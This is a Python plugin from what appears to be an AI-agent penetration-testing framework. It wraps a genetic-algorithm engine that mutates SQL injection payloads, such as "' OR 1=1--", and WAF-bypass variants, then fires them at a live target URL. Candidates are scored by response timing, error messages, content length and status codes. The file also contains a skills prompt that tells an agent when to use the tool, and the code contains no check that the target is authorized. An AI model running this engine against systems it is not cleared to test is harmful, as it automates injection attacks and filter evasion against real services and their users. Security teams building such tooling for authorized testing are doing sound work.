"""Plugin wrapper for the genetic payload evolution engine.

The sandbox executes the actual probing/evolution as a self-contained
Python script (same execution model every plugin uses — see
``strix.plugins.traffic.securityheaders`` for the simplest example). Rather
than hand-copy the GA/fitness logic into a second, driftable string
template, this embeds the *real* ``payload_genetics``/``fitness_functions``
source via ``inspect.getsource`` — the sandbox runs exactly the code
``tests/test_payload_genetics.py`` and ``tests/test_fitness_functions.py``
already verify.
"""

from __future__ import annotations

import inspect
import shlex
import textwrap
from typing import Any

from mcp.types import Tool

from strix.evolution import fitness_functions, payload_genetics
from strix.plugins.base import BasePlugin


# Technique -> fitness-function weighting. Each technique leans on the
# detection signal that actually matters for it (time-based blind SQLi
# cares about response_time, not content length; a WAF-bypass search cares
# about status code, not timing).
_TECHNIQUE_WEIGHTS: dict[str, dict[str, float]] = {
    "sqli_time": {
        "response_time": 0.7, "error_message": 0.1, "content_length": 0.1, "status_code": 0.1,
    },
    "sqli_error": {
        "response_time": 0.05, "error_message": 0.75, "content_length": 0.1, "status_code": 0.1,
    },
    "sqli_boolean": {
        "response_time": 0.05, "error_message": 0.15, "content_length": 0.7, "status_code": 0.1,
    },
    "waf_bypass": {
        "response_time": 0.1, "error_message": 0.1, "content_length": 0.1, "status_code": 0.7,
    },
    "generic": dict(fitness_functions._DEFAULT_WEIGHTS),
}

_EMBEDDED_OBJECTS = (
    fitness_functions.ProbeResult,
    fitness_functions.response_time_fitness,
    fitness_functions.error_message_fitness,
    fitness_functions.content_length_fitness,
    fitness_functions.status_code_fitness,
    fitness_functions.combined_fitness,
    payload_genetics.Individual,
    payload_genetics.EvolutionResult,
    payload_genetics.mutate_case,
    payload_genetics.mutate_encode_char,
    payload_genetics.mutate_comment_injection,
    payload_genetics.mutate_whitespace,
    payload_genetics.mutate_keyword_substitution,
    payload_genetics.mutate,
    payload_genetics.crossover,
    payload_genetics.PayloadGeneticAlgorithm,
)


def _embedded_engine_source() -> str:
    """The exact, tested GA + fitness-function source, ready to paste into
    a sandbox script. Constants the embedded functions/classes close over
    (``_ERROR_SIGNATURES``, ``_SQL_KEYWORDS``, ``_MUTATORS``, ...) are
    re-declared from their live values so the embedded code doesn't need
    the original module import."""
    constants = f"""
from __future__ import annotations

import random, urllib.parse
from dataclasses import dataclass, field
from typing import Any

_ERROR_SIGNATURES = {fitness_functions._ERROR_SIGNATURES!r}
_SQL_KEYWORDS = {payload_genetics._SQL_KEYWORDS!r}
_KEYWORD_SUBSTITUTIONS = {payload_genetics._KEYWORD_SUBSTITUTIONS!r}
_WHITESPACE_REPLACEMENTS = {payload_genetics._WHITESPACE_REPLACEMENTS!r}
""".strip()
    bodies = "\n\n".join(inspect.getsource(obj) for obj in _EMBEDDED_OBJECTS)
    mutators_binding = (
        "_MUTATORS = (mutate_case, mutate_encode_char, mutate_comment_injection, "
        "mutate_whitespace, mutate_keyword_substitution)"
    )
    return f"{constants}\n\n\n{bodies}\n\n{mutators_binding}"


def _evolve_script(
    target_url: str,
    base_payload: str,
    baseline_payload: str,
    technique: str,
    payload_field: str,
    method: str,
    extra_json: dict[str, Any],
    headers: dict[str, Any],
    generations: int,
    population_size: int,
    output_file: str,
) -> str:
    engine_source = _embedded_engine_source()
    weights = _TECHNIQUE_WEIGHTS.get(technique, _TECHNIQUE_WEIGHTS["generic"])

    driver = textwrap.dedent(f"""
        import json, time, requests

        TARGET_URL = {target_url!r}
        PAYLOAD_FIELD = {payload_field!r}
        METHOD = {method!r}
        EXTRA_JSON = {extra_json!r}
        HEADERS = {headers!r}
        WEIGHTS = {weights!r}

        def _probe(payload):
            body = dict(EXTRA_JSON)
            body[PAYLOAD_FIELD] = payload
            start = time.time()
            try:
                if METHOD.upper() == "GET":
                    r = requests.request(
                        METHOD, TARGET_URL, params=body, headers=dict(HEADERS),
                        timeout=20, verify=False,
                    )
                else:
                    r = requests.request(
                        METHOD, TARGET_URL, json=body, headers=dict(HEADERS),
                        timeout=20, verify=False,
                    )
                elapsed = time.time() - start
                return ProbeResult(
                    payload=payload, status_code=r.status_code, response_time=elapsed,
                    content_length=len(r.content), body_excerpt=r.text[:2000],
                )
            except Exception as e:
                return ProbeResult(
                    payload=payload, status_code=0, response_time=time.time() - start,
                    content_length=0, error=str(e),
                )

        BASELINE = _probe({baseline_payload!r})

        def evaluator(payload):
            result = _probe(payload)
            return combined_fitness(result, BASELINE, weights=WEIGHTS)

        ga = PayloadGeneticAlgorithm(
            evaluator=evaluator, population_size={population_size}, max_generations={generations},
        )
        result = ga.run({base_payload!r})

        summary = {{
            "best_payload": result.best_payload, "best_fitness": round(result.best_fitness, 4),
            "generations_run": result.generations_run, "converged_early": result.converged_early,
            "fitness_history": [round(f, 4) for f in result.history],
        }}
        with open({output_file!r}, "w") as f:
            json.dump(summary, f, indent=2)
        print(json.dumps(summary, indent=2))
    """).strip()

    return f"{engine_source}\n\n\n{driver}"


class EvolutionPlugin(BasePlugin):
    name = "evolution"
    category = "web"

    def dockerfile_snippet(self) -> str:
        return "RUN pip install --break-system-packages requests"

    def register_tools(self) -> list[Tool]:
        return [
            Tool(
                name="evolve_payload",
                description=(
                    "Evolve a base payload against a live target using a genetic algorithm "
                    "(population 20, up to 50 generations by default): mutates encoding, "
                    "case, keywords, and WAF-bypass techniques, keeping whatever scores "
                    "highest on timing/error/length/status-code differential signals. Use "
                    "when a direct tool (sqlmap, dalfox) found nothing but you suspect "
                    "filtering/WAF is blocking an otherwise-working payload shape."
                ),
                inputSchema={
                    "type": "object",
                    "properties": {
                        "target_url": {"type": "string"},
                        "base_payload": {
                            "type": "string",
                            "description": "Starting payload to evolve from (e.g. \"' OR 1=1--\").",
                        },
                        "baseline_payload": {
                            "type": "string",
                            "default": "1",
                            "description": "Benign control value the baseline response is "
                            "measured from — must not itself trigger the vulnerability.",
                        },
                        "technique": {
                            "type": "string",
                            "enum": list(_TECHNIQUE_WEIGHTS.keys()),
                            "default": "generic",
                        },
                        "payload_field": {"type": "string", "default": "q"},
                        "method": {"type": "string", "default": "GET"},
                        "extra_json": {"type": "object", "default": {}},
                        "headers": {"type": "object", "default": {}},
                        "generations": {"type": "integer", "default": 50},
                        "population_size": {"type": "integer", "default": 20},
                        "output_file": {
                            "type": "string", "default": "/workspace/evolved_payload.json"
                        },
                    },
                    "required": ["target_url", "base_payload"],
                },
            ),
        ]

    def skills_prompt(self) -> str:
        return """When to evolve a payload:
- Only after a direct tool (sqlmap, dalfox, a manual payload) found nothing — \
this is expensive (up to 50 generations x 20 individuals = up to 1000 requests) \
and shouldn't be the first thing tried
- Pick 'technique' to match what you're actually looking for: sqli_time for \
blind time-based, sqli_error for error-based, sqli_boolean for boolean-based, \
waf_bypass when you suspect a filter is blocking an otherwise-correct payload
- baseline_payload MUST be a genuinely benign value — if it accidentally \
triggers the vulnerability too, every fitness score comes out near zero and \
the evolution can't find a signal
- A best_fitness above ~0.5 is worth manually verifying; the evolved payload \
is a lead, not a confirmed finding on its own"""

    def build_command(self, tool_name: str, arguments: dict[str, Any]) -> str:
        if tool_name != "evolve_payload":
            raise NotImplementedError(f"evolution has no build_command for {tool_name!r}")

        script = _evolve_script(
            target_url=arguments["target_url"],
            base_payload=arguments["base_payload"],
            baseline_payload=arguments.get("baseline_payload") or "1",
            technique=arguments.get("technique") or "generic",
            payload_field=arguments.get("payload_field") or "q",
            method=arguments.get("method") or "GET",
            extra_json=arguments.get("extra_json") or {},
            headers=arguments.get("headers") or {},
            generations=int(arguments.get("generations") or 50),
            population_size=int(arguments.get("population_size") or 20),
            output_file=arguments.get("output_file") or "/workspace/evolved_payload.json",
        )
        return f"python3 -c {shlex.quote(script)}"
